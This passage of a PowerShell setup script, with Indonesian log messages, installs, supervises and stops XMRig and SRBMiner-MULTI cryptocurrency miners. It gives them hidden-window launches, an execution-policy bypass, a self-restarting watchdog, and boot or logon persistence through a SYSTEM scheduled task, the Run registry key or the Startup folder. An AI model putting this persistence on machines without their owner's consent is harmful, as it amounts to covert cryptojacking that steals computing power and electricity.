            if (Test-PidAlive $pidNum) { [void]$res.Add($pidNum) }
        }
    }
    return @($res)
}

function Get-MatchingWatchdogPids {
    param([string]$Worker)
    $res = New-Object System.Collections.Generic.List[int]
    $esc = [regex]::Escape($Worker)
    foreach ($proc in (Get-CimOrWmi 'Win32_Process')) {
        $pidNum = [int]$proc.ProcessId
        if ($pidNum -eq $PID) { continue }
        $cmd = [string]$proc.CommandLine
        if (-not $cmd) { continue }
        if ($cmd -imatch ("srbminer_wd_${esc}\.ps1") -or $cmd -imatch ("boot_${esc}\.ps1")) {
            if (Test-PidAlive $pidNum) { [void]$res.Add($pidNum) }
        }
    }
    return @($res)
}

function Stop-PidList {
    param([int[]]$Pids)
    $uniq = @($Pids | Where-Object { $_ -gt 0 -and $_ -ne $PID } | Select-Object -Unique)
    if ($uniq.Count -eq 0) { return $true }
    foreach ($tp in $uniq) {
        try { Stop-Process -Id $tp -ErrorAction SilentlyContinue } catch {}
    }
    for ($i = 0; $i -lt 8; $i++) {
        $alive = @($uniq | Where-Object { Test-PidAlive $_ })
        if ($alive.Count -eq 0) { return $true }
        Start-Sleep -Milliseconds 500
    }
    foreach ($tp in $uniq) {
        if (Test-PidAlive $tp) {
            try { Stop-Process -Id $tp -Force -ErrorAction SilentlyContinue } catch {}
        }
    }
    Start-Sleep -Milliseconds 500
    $rem = @($uniq | Where-Object { Test-PidAlive $_ })
    return ($rem.Count -eq 0)
}

function Get-KnownStateDirs {
    $dirs = New-Object System.Collections.Generic.List[string]
    foreach ($d in @($State.DataDir, $State.RuntimeDir)) {
        if ($d -and (Test-Path -LiteralPath $d) -and (-not $dirs.Contains($d))) { [void]$dirs.Add($d) }
    }
    if ($env:ProgramData) {
        foreach ($sub in @('srbminer\state', 'srbminer\run')) {
            $p = Join-Path $env:ProgramData $sub
            if ((Test-Path -LiteralPath $p) -and (-not $dirs.Contains($p))) { [void]$dirs.Add($p) }
        }
    }
    if ($env:LOCALAPPDATA) {
        $p = Join-Path $env:LOCALAPPDATA 'srbminer\state'
        if ((Test-Path -LiteralPath $p) -and (-not $dirs.Contains($p))) { [void]$dirs.Add($p) }
    }
    if ($env:TEMP) {
        Get-ChildItem -Path $env:TEMP -Directory -Filter 'miner_*' -ErrorAction SilentlyContinue | ForEach-Object {
            if (-not $dirs.Contains($_.FullName)) { [void]$dirs.Add($_.FullName) }
        }
    }
    return @($dirs)
}

function Get-TaskName { param([string]$Worker) return "SetupMiner-$Worker" }

function Stop-TaskForWorker {
    $ErrorActionPreference = 'Continue'
    param([string]$Worker)
    if (-not (Get-Command 'schtasks.exe' -ErrorAction SilentlyContinue)) { return }
    $tn = Get-TaskName $Worker
    try {
        & schtasks.exe /Query /TN $tn >$null 2>&1
        if ($LASTEXITCODE -eq 0) {
            Log-Info "Menghentikan Scheduled Task $tn..."
            & schtasks.exe /End /TN $tn >$null 2>&1
        }
    } catch {}
}

function Stop-Worker {
    param([string]$Worker)
    $ok = $true
    Stop-TaskForWorker $Worker

    $wTargets = New-Object System.Collections.Generic.List[int]
    $mTargets = New-Object System.Collections.Generic.List[int]
    foreach ($dir in (Get-KnownStateDirs)) {
        $wp = Read-AlivePid (Join-Path $dir "srbminer_wd_${Worker}.pid") 'watchdog' $Worker
        if ($wp -gt 0) { [void]$wTargets.Add($wp) }
        $mp = Read-AlivePid (Join-Path $dir "srbminer_${Worker}.pid") 'miner' $Worker
        if ($mp -gt 0) { [void]$mTargets.Add($mp) }
    }
    foreach ($wp in (Get-MatchingWatchdogPids $Worker)) { [void]$wTargets.Add($wp) }
    if ($wTargets.Count -gt 0) {
        Log-Info "Menghentikan watchdog/supervisor untuk worker '$Worker'..."
        if (-not (Stop-PidList $wTargets.ToArray())) { $ok = $false }
    }
    foreach ($mp in (Get-MatchingMinerPids $Worker)) { [void]$mTargets.Add($mp) }
    if ($mTargets.Count -gt 0) {
        Log-Info "Menghentikan miner untuk worker '$Worker'..."
        if (-not (Stop-PidList $mTargets.ToArray())) { $ok = $false }
    }
    foreach ($dir in (Get-KnownStateDirs)) {
        Remove-Item -LiteralPath (Join-Path $dir "srbminer_wd_${Worker}.pid") -Force -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath (Join-Path $dir "srbminer_${Worker}.pid") -Force -ErrorAction SilentlyContinue
    }
    return $ok
}

function Write-RunnerScripts {
    Log-Info "Membuat runner script ($($State.ActiveEngine)): $($State.RunnerScript)"
    if ($State.ActiveEngine -eq 'cpu') {
        $dirE = Escape-CmdText $State.XmrigDir
        $binE = Escape-CmdText $State.XmrigBin
        $logE = Escape-CmdText $Cfg.LogFile
        $tlsPart = if ($State.XmrTlsResolved -eq '1') { ' --tls' } else { '' }
        $thrPart = if ([int]$Cfg.XmrThreads -gt 0) { " --threads=$($Cfg.XmrThreads)" } else { " --cpu-max-threads-hint=$($Cfg.XmrMaxHint)" }
        $argsLine = Escape-CmdText ("-o `"$($State.SelectedPool)`" -u `"$($State.FullWallet)`" -p $($State.WorkerSafe) -a rx/0 --donate-level=$($Cfg.XmrDonate)$tlsPart$thrPart --no-color")
        $fg = "@echo off`r`ncd /d `"$dirE`" || exit /b 1`r`n`"$binE`" $argsLine`r`n"
        $bg = "@echo off`r`ncd /d `"$dirE`" || exit /b 1`r`n`"$binE`" $argsLine >> `"$logE`" 2>&1`r`n"
    } else {
        $dirE = Escape-CmdText $State.MinerDir
        $binE = Escape-CmdText $State.MinerBin
        $logE = Escape-CmdText $Cfg.LogFile
        $argsLine = Escape-CmdText ("--algorithm pearlhash --pool `"$($State.SelectedPool)`" --wallet `"$($State.FullWallet)`" --worker $($State.WorkerSafe)")
        $fg = "@echo off`r`ncd /d `"$dirE`" || exit /b 1`r`n`"$binE`" $argsLine`r`n"
        $bg = "@echo off`r`ncd /d `"$dirE`" || exit /b 1`r`n`"$binE`" $argsLine >> `"$logE`" 2>&1`r`n"
    }
    [System.IO.File]::WriteAllText($State.RunnerScript, $fg, [System.Text.Encoding]::ASCII)
    [System.IO.File]::WriteAllText($State.RunnerBgScript, $bg, [System.Text.Encoding]::ASCII)
}

function Write-WatchdogScript {
    [void](Ensure-Dir $State.DataDir)
    $wkEsc = $State.WorkerSafe
    $rtQ = $State.RuntimeDir.Replace("'", "''")
    $dtQ = $State.DataDir.Replace("'", "''")
    $pidQ = $Cfg.PidFile.Replace("'", "''")
    $wdPidQ = $State.WatchdogPidFile.Replace("'", "''")
    $runBgQ = $State.RunnerBgScript.Replace("'", "''")
    $errQ = $Cfg.ErrLog.Replace("'", "''")
    $logDirQ = (Split-Path -Path $Cfg.LogFile -Parent).Replace("'", "''")
    $errDirQ = (Split-Path -Path $Cfg.ErrLog -Parent).Replace("'", "''")

    $wdCode = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$wdPidFile = '$wdPidQ'
`$minerPidFile = '$pidQ'
`$runnerBg = '$runBgQ'
`$errLog = '$errQ'
`$worker = '$wkEsc'
foreach (`$d in @('$rtQ', '$dtQ', '$logDirQ', '$errDirQ')) {
    if (`$d -and -not (Test-Path -LiteralPath `$d)) { New-Item -ItemType Directory -Path `$d -Force | Out-Null }
}

function Test-MinerAlive([int]`$p) {
    if (`$p -le 0) { return `$false }
    try {
        `$gp = Get-Process -Id `$p -ErrorAction Stop
        if (`$gp.HasExited) { return `$false }
        `$w = Get-CimInstance Win32_Process -Filter "ProcessId=`$p" -ErrorAction SilentlyContinue
        if (-not `$w) { `$w = Get-WmiObject Win32_Process -Filter "ProcessId=`$p" -ErrorAction SilentlyContinue }
        if (-not `$w) { return `$true }
        `$cmd = [string]`$w.CommandLine
        `$esc = [regex]::Escape(`$worker)
        return (`$cmd -imatch "SRBMiner-MULTI.*--worker\s+[\x22']?`$esc[\x22']?(\s|`$)" -or `$cmd -imatch "xmrig.*-p\s+[\x22']?`$esc[\x22']?(\s|`$)" -or `$cmd -imatch "run_`${esc}(_bg)?\.cmd")
    } catch { return `$false }
}

function Start-MinerDetached {
    `$psi = New-Object System.Diagnostics.ProcessStartInfo
    `$psi.FileName = 'cmd.exe'
    `$psi.Arguments = '/c ""' + `$runnerBg + '""'
    `$psi.UseShellExecute = `$false
    `$psi.CreateNoWindow = `$true
    `$proc = [System.Diagnostics.Process]::Start(`$psi)
    Start-Sleep -Milliseconds 800
    `$esc = [regex]::Escape(`$worker)
    `$child = Get-CimInstance Win32_Process -ErrorAction SilentlyContinue | Where-Object {
        (`$_.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe`$') -and ([string]`$_.CommandLine -imatch "(-p|--worker)\s+[\x22']?`$esc[\x22']?(\s|`$)")
    } | Select-Object -First 1
    if (-not `$child) {
        `$child = Get-WmiObject Win32_Process -ErrorAction SilentlyContinue | Where-Object {
            (`$_.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe`$') -and ([string]`$_.CommandLine -imatch "(-p|--worker)\s+[\x22']?`$esc[\x22']?(\s|`$)")
        } | Select-Object -First 1
    }
    `$trackPid = if (`$child) { [int]`$child.ProcessId } else { [int]`$proc.Id }
    [System.IO.File]::WriteAllText(`$minerPidFile, [string]`$trackPid)
    return `$trackPid
}

`$crashCnt = 0
`$winStart = Get-Date
while (`$true) {
    Start-Sleep -Seconds 5
    `$mpid = 0
    if (Test-Path -LiteralPath `$minerPidFile) {
        `$raw = ([System.IO.File]::ReadAllText(`$minerPidFile)).Trim()
        if (`$raw -match '^\d+`$') { `$mpid = [int]`$raw }
    }
    if (-not (Test-MinerAlive `$mpid)) {
        if (((Get-Date) - `$winStart).TotalSeconds -gt 60) {
            `$winStart = Get-Date
            `$crashCnt = 0
        }
        `$crashCnt++
        `$ts = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        if (`$crashCnt -gt 5) {
            Add-Content -LiteralPath `$errLog -Value "[`$ts] [WATCHDOG] [ERR] Circuit breaker aktif (>5 restart/60s); berhenti."
            Remove-Item -LiteralPath `$wdPidFile -Force -ErrorAction SilentlyContinue
            exit 1
        }
        Add-Content -LiteralPath `$errLog -Value "[`$ts] [WATCHDOG] Miner (PID `$mpid) mati; restart #`$crashCnt..."
        [void](Start-MinerDetached)
    }
}
"@
    [System.IO.File]::WriteAllText($State.WatchdogScript, $wdCode, [System.Text.Encoding]::ASCII)
}

function Write-BootScript {
    $wkEsc = $State.WorkerSafe
    $rtQ = $State.RuntimeDir.Replace("'", "''")
    $dtQ = $State.DataDir.Replace("'", "''")
    $pidQ = $Cfg.PidFile.Replace("'", "''")
    $wdPidQ = $State.WatchdogPidFile.Replace("'", "''")
    $runBgQ = $State.RunnerBgScript.Replace("'", "''")
    $wdQ = $State.WatchdogScript.Replace("'", "''")
    $errQ = $Cfg.ErrLog.Replace("'", "''")
    $logDirQ = (Split-Path -Path $Cfg.LogFile -Parent).Replace("'", "''")
    $errDirQ = (Split-Path -Path $Cfg.ErrLog -Parent).Replace("'", "''")
    $eng = $State.ActiveEngine
    $useWd = $Cfg.Watchdog

    $bootCode = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$mode = if (`$args.Count -gt 0) { [string]`$args[0] } else { '' }
`$worker = '$wkEsc'
`$minerPidFile = '$pidQ'
`$wdPidFile = '$wdPidQ'
`$runnerBg = '$runBgQ'
`$wdScript = '$wdQ'
`$errLog = '$errQ'
`$engine = '$eng'
`$useWd = '$useWd'

foreach (`$d in @('$rtQ', '$dtQ', '$logDirQ', '$errDirQ')) {
    if (`$d -and -not (Test-Path -LiteralPath `$d)) { New-Item -ItemType Directory -Path `$d -Force | Out-Null }
}

function Wait-Network {
    for (`$i = 0; `$i -lt 30; `$i++) {
        try {
            `$r = Get-NetRoute -DestinationPrefix '0.0.0.0/0' -ErrorAction Stop
            if (`$r) { return }
        } catch {}
        try {
            foreach (`$ni in [System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces()) {
                if (`$ni.OperationalStatus -eq 'Up' -and `$ni.NetworkInterfaceType -ne 'Loopback') {
                    if (`$ni.GetIPProperties().GatewayAddresses.Count -gt 0) { return }
                }
            }
        } catch {}
        Start-Sleep -Seconds 2
    }
}

function Test-PidMatch([int]`$p, [string]`$role) {
    if (`$p -le 0) { return `$false }
    try {
        `$gp = Get-Process -Id `$p -ErrorAction Stop
        if (`$gp.HasExited) { return `$false }
        `$w = Get-CimInstance Win32_Process -Filter "ProcessId=`$p" -ErrorAction SilentlyContinue
        if (-not `$w) { `$w = Get-WmiObject Win32_Process -Filter "ProcessId=`$p" -ErrorAction SilentlyContinue }
        if (-not `$w) { return `$true }
        `$cmd = [string]`$w.CommandLine
        `$esc = [regex]::Escape(`$worker)
        if (`$role -eq 'miner') {
            return (`$cmd -imatch "SRBMiner-MULTI.*--worker\s+[\x22']?`$esc[\x22']?(\s|`$)" -or `$cmd -imatch "xmrig.*-p\s+[\x22']?`$esc[\x22']?(\s|`$)" -or `$cmd -imatch "run_`${esc}(_bg)?\.cmd")
        }
        return (`$cmd -imatch "srbminer_wd_`${esc}\.ps1")
    } catch { return `$false }
}

function Start-MinerBg {
    `$psi = New-Object System.Diagnostics.ProcessStartInfo
    `$psi.FileName = 'cmd.exe'
    `$psi.Arguments = '/c ""' + `$runnerBg + '""'
    `$psi.UseShellExecute = `$false
    `$psi.CreateNoWindow = `$true
    `$proc = [System.Diagnostics.Process]::Start(`$psi)
    Start-Sleep -Milliseconds 800
    `$esc = [regex]::Escape(`$worker)
    `$child = Get-CimInstance Win32_Process -ErrorAction SilentlyContinue | Where-Object {
        (`$_.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe`$') -and ([string]`$_.CommandLine -imatch "(-p|--worker)\s+[\x22']?`$esc[\x22']?(\s|`$)")
    } | Select-Object -First 1
    if (-not `$child) {
        `$child = Get-WmiObject Win32_Process -ErrorAction SilentlyContinue | Where-Object {
            (`$_.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe`$') -and ([string]`$_.CommandLine -imatch "(-p|--worker)\s+[\x22']?`$esc[\x22']?(\s|`$)")
        } | Select-Object -First 1
    }
    `$trackPid = if (`$child) { [int]`$child.ProcessId } else { [int]`$proc.Id }
    [System.IO.File]::WriteAllText(`$minerPidFile, [string]`$trackPid)
    return `$proc
}

if (`$mode -ieq '-Exec') {
    Wait-Network
    [System.IO.File]::WriteAllText(`$wdPidFile, [string]`$PID)
    `$crashCnt = 0
    `$winStart = Get-Date
    while (`$true) {
        `$p = Start-MinerBg
        `$p.WaitForExit()
        if (((Get-Date) - `$winStart).TotalSeconds -gt 60) {
            `$winStart = Get-Date
            `$crashCnt = 0
        }
        `$crashCnt++
        `$ts = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        if (`$crashCnt -gt 5) {
            Add-Content -LiteralPath `$errLog -Value "[`$ts] [SUPERVISOR] [ERR] Circuit breaker aktif (>5 restart/60s); berhenti."
            Remove-Item -LiteralPath `$wdPidFile -Force -ErrorAction SilentlyContinue
            exit 1
        }
        Add-Content -LiteralPath `$errLog -Value "[`$ts] [SUPERVISOR] Miner berhenti (exit=`$(`$p.ExitCode)); restart #`$crashCnt dalam 5s..."
        Start-Sleep -Seconds 5
    }
}

if (`$mode -ieq '-WaitBoot') { Wait-Network }

`$curM = 0
if (Test-Path -LiteralPath `$minerPidFile) {
    `$raw = ([System.IO.File]::ReadAllText(`$minerPidFile)).Trim()
    if (`$raw -match '^\d+`$') { `$curM = [int]`$raw }
}
if (-not (Test-PidMatch `$curM 'miner')) { [void](Start-MinerBg) }

if (`$useWd -eq '1' -and (Test-Path -LiteralPath `$wdScript)) {
    `$curW = 0
    if (Test-Path -LiteralPath `$wdPidFile) {
        `$raw = ([System.IO.File]::ReadAllText(`$wdPidFile)).Trim()
        if (`$raw -match '^\d+`$') { `$curW = [int]`$raw }
    }
    if (-not (Test-PidMatch `$curW 'watchdog')) {
        `$ps = Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', ('"' + `$wdScript + '"')) -WindowStyle Hidden -PassThru
        [System.IO.File]::WriteAllText(`$wdPidFile, [string]`$ps.Id)
    }
}
"@
    [System.IO.File]::WriteAllText($State.BootScript, $bootCode, [System.Text.Encoding]::ASCII)
}

function Remove-AutostartForWorker {
    $ErrorActionPreference = 'Continue'
    param([string]$Worker)
    $tn = Get-TaskName $Worker
    if (Get-Command 'schtasks.exe' -ErrorAction SilentlyContinue) {
        try {
            & schtasks.exe /Query /TN $tn >$null 2>&1
            if ($LASTEXITCODE -eq 0) {
                & schtasks.exe /End /TN $tn >$null 2>&1
                & schtasks.exe /Delete /TN $tn /F >$null 2>&1
            }
        } catch {}
    }
    $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    try {
        if (Get-ItemProperty -Path $runKey -Name $tn -ErrorAction SilentlyContinue) {
            Remove-ItemProperty -Path $runKey -Name $tn -ErrorAction SilentlyContinue
        }
    } catch {}
    if ($env:APPDATA) {
        $lnk = Join-Path $env:APPDATA ("Microsoft\Windows\Start Menu\Programs\Startup\" + $tn + ".cmd")
        Remove-Item -LiteralPath $lnk -Force -ErrorAction SilentlyContinue
    }
}

function Get-AutostartStatus {
    $ErrorActionPreference = 'Continue'
    param([string]$Worker)
    $tn = Get-TaskName $Worker
    if (Get-Command 'schtasks.exe' -ErrorAction SilentlyContinue) {
        try {
            $svc = New-Object -ComObject 'Schedule.Service'
            $svc.Connect()
            $folder = $svc.GetFolder('\')
            $task = $folder.GetTask($tn)
            if ($task) {
                $st = if ($task.Enabled) { 'ENABLED' } else { 'disabled' }
                return "$st (schtasks: $tn)"
            }
        } catch {
            try {
                & schtasks.exe /Query /TN $tn >$null 2>&1
                if ($LASTEXITCODE -eq 0) { return "ENABLED (schtasks: $tn)" }
            } catch {}
        }
    }
    $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    if (Get-ItemProperty -Path $runKey -Name $tn -ErrorAction SilentlyContinue) {
        return "ENABLED (registry: HKCU Run\$tn)"
    }
    if ($env:APPDATA) {
        $lnk = Join-Path $env:APPDATA ("Microsoft\Windows\Start Menu\Programs\Startup\" + $tn + ".cmd")
        if (Test-Path -LiteralPath $lnk) { return "ENABLED (startup: $tn.cmd)" }
    }
    return 'off'
}

function Install-AutostartForWorker {
    $ErrorActionPreference = 'Continue'
    $State.AutostartInst = '0'
    $State.AutostartRef = '-'
    $State.AutostartStatus = 'off'
    if ($Cfg.Autostart -ne '1' -or $State.AutostartMethod -eq 'none') { return $false }

    Remove-AutostartForWorker $State.WorkerSafe
    $tn = Get-TaskName $State.WorkerSafe
    $psExe = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    if (-not (Test-Path -LiteralPath $psExe)) { $psExe = 'powershell.exe' }

    switch ($State.AutostartMethod) {
        'schtasks' {
            $xmlFile = Join-Path $State.RuntimeDir ("task_" + $State.WorkerSafe + ".xml")
            [void]$State.CleanupFiles.Add($xmlFile)
            $escCmd = [System.Security.SecurityElement]::Escape($psExe)
            $escWork = [System.Security.SecurityElement]::Escape($State.InstallDir)
            $escDesc = [System.Security.SecurityElement]::Escape("Setup-Miner Worker $($State.WorkerSafe) ($($State.ActiveEngine))")
            if ($State.Unprivileged -eq '0') {
                $triggerXml = "<BootTrigger><Enabled>true</Enabled><Delay>PT15S</Delay></BootTrigger>"
                $principalXml = "<Principal id=`"Author`"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal>"
            } else {
                $escSid = [System.Security.SecurityElement]::Escape($State.UserSid)
                $triggerXml = "<LogonTrigger><Enabled>true</Enabled><UserId>$escSid</UserId></LogonTrigger>"
                $principalXml = "<Principal id=`"Author`"><UserId>$escSid</UserId><LogonType>InteractiveToken</LogonType><RunLevel>LeastPrivilege</RunLevel></Principal>"
            }
            $taskArgs = [System.Security.SecurityElement]::Escape("-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$($State.BootScript)`" -Exec")
            $xml = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>$escDesc</Description>
  </RegistrationInfo>
  <Triggers>
    $triggerXml
  </Triggers>
  <Principals>
    $principalXml
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>false</Hidden>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <RestartOnFailure>
      <Interval>PT1M</Interval>
      <Count>5</Count>
    </RestartOnFailure>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>$escCmd</Command>
      <Arguments>$taskArgs</Arguments>
      <WorkingDirectory>$escWork</WorkingDirectory>
    </Exec>
  </Actions>
</Task>
"@
            [System.IO.File]::WriteAllText($xmlFile, $xml, [System.Text.Encoding]::Unicode)
            & schtasks.exe /Create /TN $tn /XML $xmlFile /F >$null 2>&1
            if ($LASTEXITCODE -ne 0) {
                Log-Warn "schtasks /Create gagal (exit=$LASTEXITCODE)."
                return $false
            }
            $State.AutostartInst = '1'
            $State.AutostartRef = "Task Scheduler: \$tn"
            $State.AutostartStatus = if ($State.Unprivileged -eq '0') { 'ENABLED (schtasks ONSTART/SYSTEM)' } else { 'ENABLED (schtasks ONLOGON)' }
            Log-Ok "Autostart boot aktif via Task Scheduler: $tn"
            return $true
        }
        'registry' {
            $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
            $val = "`"$psExe`" -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$($State.BootScript)`" -WaitBoot"
            Set-ItemProperty -Path $runKey -Name $tn -Value $val -ErrorAction Stop
            $State.AutostartInst = '1'
            $State.AutostartRef = "HKCU\...\Run\$tn"
            $State.AutostartStatus = 'ENABLED (registry ONLOGON)'
            Log-Ok "Autostart logon aktif via Registry HKCU Run: $tn"
            return $true
        }
        'startup' {
            $startupDir = Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'
            [void](Ensure-Dir $startupDir)
            $cmdPath = Join-Path $startupDir ($tn + '.cmd')
            $body = "@echo off`r`nstart `"`" /min `"$(Escape-CmdText $psExe)`" -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$(Escape-CmdText $State.BootScript)`" -WaitBoot`r`n"
            [System.IO.File]::WriteAllText($cmdPath, $body, [System.Text.Encoding]::ASCII)
            $State.AutostartInst = '1'
            $State.AutostartRef = $cmdPath
            $State.AutostartStatus = 'ENABLED (startup folder)'
            Log-Ok "Autostart logon aktif via Startup folder: $cmdPath"
            return $true
        }
    }
    return $false
}

function Start-MinerProcess {
    [void](Ensure-Dir $State.RuntimeDir)
    [void](Ensure-Dir $State.DataDir)
    [void](Ensure-Dir (Split-Path -Path $Cfg.LogFile -Parent))
    [void](Ensure-Dir (Split-Path -Path $Cfg.ErrLog -Parent))
    $State.ServiceManaged = '0'
    $label = if ($State.ActiveEngine -eq 'cpu') { 'XMRig (XMR CPU)' } else { 'SRBMiner-MULTI' }

    if ($Cfg.Foreground -eq '1') {
        Log-Info "Menjalankan $label di foreground (Ctrl+C untuk berhenti)..."
        Write-Manifest
        & cmd.exe /c "`"$($State.RunnerScript)`""
        exit $LASTEXITCODE
    }

    # Truncate miner log on fresh start so selftest checks only the current launch
    try { [System.IO.File]::WriteAllText($Cfg.LogFile, '', [System.Text.Encoding]::ASCII) } catch {}

    if ($State.AutostartInst -eq '1' -and $State.AutostartMethod -eq 'schtasks') {
        $tn = Get-TaskName $State.WorkerSafe
        Log-Info "Menjalankan $label melalui Task Scheduler ($tn)..."
        $prevEaRun = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
        & schtasks.exe /Run /TN $tn >$null 2>&1
        $runRc = $LASTEXITCODE
        $ErrorActionPreference = $prevEaRun
        $global:LASTEXITCODE = $runRc
        if ($LASTEXITCODE -ne 0) { Fail-Exit "Gagal menjalankan Scheduled Task $tn" }
        $State.ServiceManaged = '1'
        for ($w = 0; $w -lt 24; $w++) {
            $mp = Read-AlivePid $Cfg.PidFile 'miner' $State.WorkerSafe
            if ($mp -gt 0) { $State.MinerPid = $mp; break }
            Start-Sleep -Milliseconds 500
        }
        return
    }

    Log-Info "Menjalankan $label di background (log: $($Cfg.LogFile))..."
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = 'cmd.exe'
    $psi.Arguments = '/c ""' + $State.RunnerBgScript + '""'
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $proc = [System.Diagnostics.Process]::Start($psi)
    Start-Sleep -Milliseconds 800
    $esc = [regex]::Escape($State.WorkerSafe)
    $child = Get-CimOrWmi 'Win32_Process' | Where-Object {
        ($_.Name -imatch '^(xmrig|SRBMiner-MULTI)\.exe$') -and ([string]$_.CommandLine -imatch "(-p|--worker)\s+[\x22']?$esc[\x22']?(\s|$)")
    } | Select-Object -First 1
    $State.MinerPid = if ($child) { [int]$child.ProcessId } else { [int]$proc.Id }
    [System.IO.File]::WriteAllText($Cfg.PidFile, [string]$State.MinerPid)
}

function Test-VerifyRuntime {
    if ($Cfg.SkipSelftest -eq '1') {
        $State.SelftestStatus = 'SKIPPED (--skip-selftest)'
        return
    }
    Log-Info 'Menjalankan self-test startup (>=6 detik)...'
    for ($t = 0; $t -lt 6; $t++) {
        if ($State.ServiceManaged -eq '1') {
            $mp = Read-AlivePid $Cfg.PidFile 'miner' $State.WorkerSafe
            if ($mp -gt 0) { $State.MinerPid = $mp }
        }
        if (-not (Test-PidAlive $State.MinerPid)) {
            Log-Err "Miner berhenti prematur pada detik ke-$t. Isi log ($($Cfg.LogFile)):"
            if (Test-Path -LiteralPath $Cfg.LogFile) {
                (Get-Content -LiteralPath $Cfg.LogFile -Tail 30 -ErrorAction SilentlyContinue) | ForEach-Object { [Console]::Error.WriteLine($_) }
            }
            [void](Stop-Worker $State.WorkerSafe)
            if ($State.AutostartInst -eq '1') { Remove-AutostartForWorker $State.WorkerSafe }
            Remove-Item -LiteralPath $Cfg.PidFile -Force -ErrorAction SilentlyContinue
            Fail-Exit 'Self-test startup gagal.'
        }
        Start-Sleep -Seconds 1
    }

    if (Test-Path -LiteralPath $Cfg.LogFile) {
        $logTxt = [System.IO.File]::ReadAllText($Cfg.LogFile)
        $fatalPat = if ($State.ActiveEngine -eq 'cpu') {
            'no active pools|invalid wallet|banned|is not recognized|Access is denied'
        } else {
            'No devices found|No GPU|0 GPU|No OpenCL platforms|CUDA driver version is insufficient|Access is denied'
        }
        if ($logTxt -imatch $fatalPat) {
            Log-Err "Error fatal terdeteksi di log ($($Cfg.LogFile)):"
            (Get-Content -LiteralPath $Cfg.LogFile -Tail 30 -ErrorAction SilentlyContinue) | ForEach-Object { [Console]::Error.WriteLine($_) }
            [void](Stop-Worker $State.WorkerSafe)
            if ($State.AutostartInst -eq '1') { Remove-AutostartForWorker $State.WorkerSafe }
            Fail-Exit 'Self-test menemukan error fatal di log.'
        }
    }
    $State.SelftestStatus = "RUNNING (PID $($State.MinerPid) stabil >=6s)"
    Log-Ok 'Self-test awal lolos.'
}

function Start-WatchdogDaemon {
    if ($State.ServiceManaged -eq '1') { return }
    if ($Cfg.Watchdog -ne '1') { return }
    Log-Info "Menjalankan watchdog supervisor ($($State.WatchdogPidFile))..."
    Write-WatchdogScript
    $psExe = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    if (-not (Test-Path -LiteralPath $psExe)) { $psExe = 'powershell.exe' }
    $ps = Start-Process -FilePath $psExe `
        -ArgumentList @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', ('"' + $State.WatchdogScript + '"')) `
        -WindowStyle Hidden -PassThru
    $State.WatchdogPid = [int]$ps.Id
    [System.IO.File]::WriteAllText($State.WatchdogPidFile, [string]$State.WatchdogPid)
}

# [6] Manifest, Status & Stop Lifecycle
function Write-Manifest {
    [void](Ensure-Dir $State.DataDir)
    $mBin = if ($State.ActiveEngine -eq 'cpu') { $State.XmrigBin } else { $State.MinerBin }
    $lines = @(
        "MANIFEST_VERSION=`"$ScriptVersion`""
        "MANIFEST_ENGINE=`"$($State.ActiveEngine)`""
        "MANIFEST_TOPOLOGY=`"$($State.TopologyId)`""
        "MANIFEST_OS=`"$($State.OsName)`""
        "MANIFEST_CPU=`"$($State.CpuModel) ($($State.CpuCores)C/$($State.CpuLogical)T)`""
        "MANIFEST_RAM_MB=`"$($State.MemAvailMb)/$($State.MemTotalMb)`""
        "MANIFEST_GPU=`"$($State.GpuSummary)`""
        "MANIFEST_WORKER=`"$($State.WorkerSafe)`""
        "MANIFEST_MODE=`"$($Cfg.Mode)`""
        "MANIFEST_POOL=`"$($State.SelectedPool)`""
        "MANIFEST_WALLET=`"$($State.FullWallet)`""
        "MANIFEST_INSTALL_DIR=`"$($State.InstallDir)`""
        "MANIFEST_DATA_DIR=`"$($State.DataDir)`""
        "MANIFEST_RUNTIME_DIR=`"$($State.RuntimeDir)`""
        "MANIFEST_MINER_BIN=`"$mBin`""
        "MANIFEST_RUNNER=`"$($State.RunnerScript)`""
        "MANIFEST_RUNNER_BG=`"$($State.RunnerBgScript)`""
